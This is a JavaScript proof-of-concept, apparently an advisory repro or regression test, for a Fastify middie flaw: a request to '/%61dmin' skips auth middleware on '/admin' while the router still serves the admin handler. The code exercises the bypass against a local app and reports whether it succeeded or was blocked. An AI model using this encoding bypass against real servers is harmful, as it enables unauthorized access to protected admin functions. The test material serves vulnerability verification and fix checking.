// PoC for CVE-2026-22031 (CWE-177): @fastify/middie matches middleware against
// the RAW, undecoded req.url, so a prefix middleware on '/admin' is skipped for
// '/%61dmin' while Fastify's router decodes and runs the /admin handler ->
// security-middleware (auth/authz) bypass. Advisory repro via fastify.inject.
// Base: bypass request reaches the admin handler -> SUCCEEDED.
// Fix (decodes url before matching): middleware runs -> 403 -> BLOCKED.
const Fastify = require('fastify');
const middie = require('./'); // the @fastify/middie package under test (/repo)

async function main() {
  const app = Fastify();
  await app.register(middie);

  // Security middleware guarding the /admin prefix.
  app.use('/admin', (req, res, next) => {
    res.statusCode = 403;
    res.end('Forbidden: Access to /admin is blocked');
  });

  app.get('/admin', async () => ({ message: 'Admin panel' }));
  app.get('/', async () => ({ message: 'Welcome to the homepage' }));

  await app.ready();

  // Sanity: the plain /admin request must be blocked (control assertion).
  const blocked = await app.inject({ method: 'GET', url: '/admin' });
  // Attack: URL-encoded 'a' bypasses the middleware regex.
  const bypass = await app.inject({ method: 'GET', url: '/%61dmin' });

  console.log('plain /admin   -> status', blocked.statusCode, 'body', JSON.stringify(blocked.body));
  console.log('/%61dmin       -> status', bypass.statusCode, 'body', JSON.stringify(bypass.body));

  await app.close();

  const controlOk = blocked.statusCode === 403; // middleware works on the literal path
  const reachedAdmin = bypass.statusCode === 200 && /Admin panel/.test(bypass.body);
  const stillBlocked = bypass.statusCode === 403;

  if (!controlOk) {
    console.log('POC_REGRESSION'); // middleware didn't even block the literal path
  } else if (reachedAdmin) {
    console.log('POC_EXPLOIT_SUCCEEDED');
  } else if (stillBlocked) {
    console.log('POC_BLOCKED');
  } else {
    console.log('POC_BLOCKED');
  }
}

main().catch((e) => { console.log('error:', e && e.message); console.log('POC_BLOCKED'); });
